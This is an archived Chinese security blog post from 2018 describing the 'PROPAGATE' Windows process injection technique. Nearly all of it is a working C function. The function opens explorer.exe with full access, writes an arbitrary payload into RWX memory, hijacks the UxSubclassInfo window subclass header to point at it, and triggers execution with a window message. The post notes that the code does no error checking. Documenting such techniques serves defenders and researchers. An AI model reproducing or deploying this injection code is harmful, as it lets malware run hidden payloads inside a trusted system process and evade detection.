---
title: Propagate
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/propagate.html
published_at: '2018-09-04'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- windows
- ATT&CK
summary: <https://github.com/odzhan/injection> <https://modexp.wordpress.com/2018/08/23/process-injection-propagate/> 它适用于Windows
  7和10，但不执行错误检查，因此可能导致explorer.exe崩溃或其他一些...
license: 版权归原作者所有
content_hash: sha256:a217aa3f96baf56e6f0d0e6a25a49d45a6ffc15563339247dd6e8ab2231de7df
---

> **原文标题**：Propagate
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/propagate.html>
> **发布日期**：2018-09-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/DF31317B9D858CFDD64A2D5AB8B8ACBD.jpg)

<https://github.com/odzhan/injection>
<https://modexp.wordpress.com/2018/08/23/process-injection-propagate/>

它适用于Windows 7和10，但不执行错误检查，因此可能导致explorer.exe崩溃或其他一些意外行为。

```stylus
VOID propagate(LPVOID payload, DWORD payloadSize) {
    HANDLE          hp, p;
    DWORD           id;
    HWND            pwh, cwh;
    SUBCLASS_HEADER sh;
    LPVOID          psh, pfnSubclass;
    SIZE_T          rd,wr;
    // 1.获取父窗口句柄
    pwh = FindWindow(L"Progman", NULL);
    //2.获取子窗口句柄
    cwh = FindWindowEx(pwh, NULL, L"SHELLDLL_DefView", NULL);
    // 3.获取子类标题的句柄
    p = GetProp(cwh, L"UxSubclassInfo");
    // 4.获取explorer.exe的进程ID
    GetWindowThreadProcessId(cwh, &id);
    // 打开explorer.exe
    hp = OpenProcess(PROCESS_ALL_ACCESS, FALSE, id);
    //6.读取当前子类标题
    ReadProcessMemory(hp, (LPVOID)p, &sh, sizeof(sh), &rd);
    // 7.为新的子类标题分配RW内存
    psh = VirtualAllocEx(hp, NULL, sizeof(sh),
        MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    //8.为有效负载分配RWX内存
    pfnSubclass = VirtualAllocEx(hp, NULL, payloadSize,
        MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    // 9. 将payload写入内存
    WriteProcessMemory(hp, pfnSubclass,
        payload, payloadSize, &wr);
    // 10.将pfnSubclass字段设置为有效负载地址，并将
    // 写回到处理内存
    sh.CallArray[0].pfnSubclass = (SUBCLASSPROC)pfnSubclass;
    WriteProcessMemory(hp, psh, &sh, sizeof(sh), &wr);

    // 11.使用SetProp
    SetProp(cwh, L"UxSubclassInfo", psh);
    // 12.触发经由窗口消息payload
    PostMessage(cwh, WM_CLOSE, 0, 0);
    // 13.恢复原始子类标题
    SetProp(cwh, L"UxSubclassInfo", p);
    // 14.可用内存和关闭句柄
    VirtualFreeEx(hp, psh, 0, MEM_DECOMMIT | MEM_RELEASE);
    VirtualFreeEx(hp, pfnSubclass, 0, MEM_DECOMMIT | MEM_RELEASE);

    CloseHandle(hp);
}
```
